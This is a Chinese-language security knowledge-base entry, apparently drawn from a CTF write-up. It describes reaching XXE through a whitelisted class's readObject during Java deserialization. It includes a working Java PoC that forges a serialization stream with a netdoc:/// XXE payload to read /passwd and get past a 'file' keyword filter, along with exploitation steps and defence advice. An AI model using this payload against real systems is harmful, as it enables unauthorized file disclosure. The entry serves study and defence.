---
id: web-java-deserialization-whitelisted-readobject-xml-xxe-netdoc
title: 反序列化白名单内类的 readObject 解析 XML 触发 XXE：同包名同 serialVersionUID 构造序列化流，netdoc:/// 绕 file 关键字读文件
type: scenario
domain: web
path: web/java/deserialization
technique: whitelisted-readobject-xml-xxe-netdoc
tags:
- web
- java
- deserialization
- xxe
- readobject
- netdoc
- file-read
- whitelist
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1249
  verified_at: '2026-12-14T12:49:50+08:00'
  notes: 已对照原文核对：ObjectInputStream resolveClass 白名单内 Man 类 readObject 解析 XML 触发 XXE、netdoc:///passwd 绕 file 关键字过滤、同包名同 serialVersionUID 并覆写 writeObject 构造序列化流，截图输出 Hello <secret> 与后续命令执行回显均一致；已把正文中含比赛名的示例包名替换为 com.example.pojo（须与目标包名一致）。原文未标注组件受影响版本，affected_versions 留空。
url: /docs/web/java/deserialization/web-java-deserialization-whitelisted-readobject-xml-xxe-netdoc/
draft: false
kb_aliases:
- 反序列化白名单 readObject XXE
- resolveClass 白名单绕过
- readObject 里解析 XML
- netdoc 绕 file 过滤
- writeObject 构造序列化流
- serialVersionUID 一致
---

## 一句话结论

原生反序列化入口用 `resolveClass` 白名单只放行业务 POJO 时，若该 POJO 的 `readObject` 会把反序列化出的字节当 XML 解析，攻击者构造该类的序列化流（本地复刻同包名同类、相同 `serialVersionUID`，覆写 `writeObject` 写入“长度 + XML 字节”）即可触发 XXE 读文件；XML 若过滤 `file` 关键字，可换用 `netdoc:///` 协议读取同一文件。

## 原理

- **白名单只限制类名，不限制类行为**：`ObjectInputStream` 子类重写 `resolveClass`，只允许 `com.example.pojo.Man` 等业务类，其他类直接拒绝。但白名单内 `Man` 自己重写了 `readObject`：先 `readInt()` 读长度、再 `read(byte[])` 读数据，然后交给 `DocumentBuilderFactory.newInstance().newDocumentBuilder().parse(ByteArrayInputStream)`。
- **默认 XML 解析器允许外部实体**：`DocumentBuilderFactory` 未设置 `disallow-doctype-decl`/禁外部实体时，XML 中的 `<!DOCTYPE ... <!ENTITY test SYSTEM "...">>` 会被解析并展开，形成 XXE。
- **构造序列化流**：本地创建与目标完全同包名（如 `com.example.pojo`，须与目标一致）的 `Man` 类，`serialVersionUID` 必须与目标一致（否则 `InvalidClassException`），并覆写 `writeObject` 控制写出内容：先 `writeInt(payload.length())`，再 `write(payload.getBytes())`。目标 `readObject` 按同样的“长度 + 字节”格式读回 XML。
- **关键字过滤绕过**：服务端过滤 XML 中的 `file`（大小写不敏感）时，改用 Java 私有 `netdoc:///` 协议——`netdoc:///passwd` 与 `file:///passwd` 一样读取本地文件，字符串里不含 `file`。
- **回显**：`readObject` 把 XML 中 `<tag>` 节点的文本赋给 `name` 字段，业务响应（如 `Hello <name>`）把文件内容带回；本例读 `/passwd` 得到第二个路由的 secret，进而进入表达式注入阶段。

## 触发条件

- Java 应用把 `ObjectInputStream.readObject()` 暴露给外部输入（反序列化接口）。
- 入口用 `resolveClass`/黑名单限制可反序列化的类，但白名单内某个类重写了 `readObject` 且内部有危险解析（XML、表达式、二次反序列化等）。
- XML 解析器未禁用 DOCTYPE 与外部实体。
- 文件内容能通过业务字段回显，或可配合外部 DTD 做 OOB 外带；存在 `file` 关键字过滤时 `netdoc` 协议可用（JDK 内置）。

## 利用步骤

1. 反编译 Jar，找到反序列化入口（`ObjectInputStream` 子类）与 `resolveClass` 白名单，确认被允许的类。
2. 审计白名单类的 `readObject`，发现 `DocumentBuilderFactory.parse` 等危险解析；确认读取格式（长度前缀 + 字节）。
3. 本地创建同包名、同 `serialVersionUID` 的类，覆写 `writeObject` 写入 XML：`<!DOCTYPE name [<!ENTITY test SYSTEM 'netdoc:///passwd'>]><name>&test;</name>`。
4. 序列化该对象（可 Base64）后 POST 到反序列化入口。
5. 从响应中读取文件内容；若目标过滤 `file`，保持使用 `netdoc:///`。

## PoC

```java
package com.example.pojo; // 须与目标类的包名一致

import java.io.*;

public class Man implements Serializable {
    public String name;
    private static final long serialVersionUID = 54618731L;

    private void writeObject(ObjectOutputStream out) throws IOException {
        String payload = "<?xml version=\"1.0\"?><!DOCTYPE name "
                + "[<!ENTITY test SYSTEM 'netdoc:///passwd'>]><name>&test;</name>";
        out.writeInt(payload.length());
        out.write(payload.getBytes());
    }
}
```

序列化该对象后 POST 到 `/server`（`ObjectInputStream` 入口），响应 `Hello <文件内容>` 即读取成功。

## 变体与关联

- **netdoc 协议**：`netdoc:///文件` 读文件、`netdoc:///目录/` 列目录，详见 [[web-generic-xxe-java-netdoc-file-directory-listing]]；被过滤时也可换 `file://` 或参数实体 + 外部 DTD 外带。
- **白名单内其他危险行为**：`readObject` 里做表达式求值、JNDI 查找、二次反序列化，同样可绕过“只限制类名”的白名单。
- **构造要点**：包名与 `serialVersionUID` 必须与目标一致；`readObject` 的读取顺序（int 长度 → 字节）必须匹配。
- **关联**：[[web-java-expression-spel-waf-bypass-scriptengine-reflection]]（本例第二阶段用同一 secret 进入 SpEL 注入）。

## 检测与防御

- 解析器加固：禁用 DOCTYPE 与外部实体（`disallow-doctype-decl=true`、禁 external-general/parameter entities），或改用默认安全的解析配置。
- 反序列化入口：除类白名单外，审计白名单类的 `readObject`/`readResolve` 等钩子，避免在其中解析不可信数据；必要时改用 JSON 等数据格式。
- 检测：请求体中出现 `netdoc:`、`file:`、`DOCTYPE` 与实体声明；反序列化接口收到异常序列化流或未知类名。
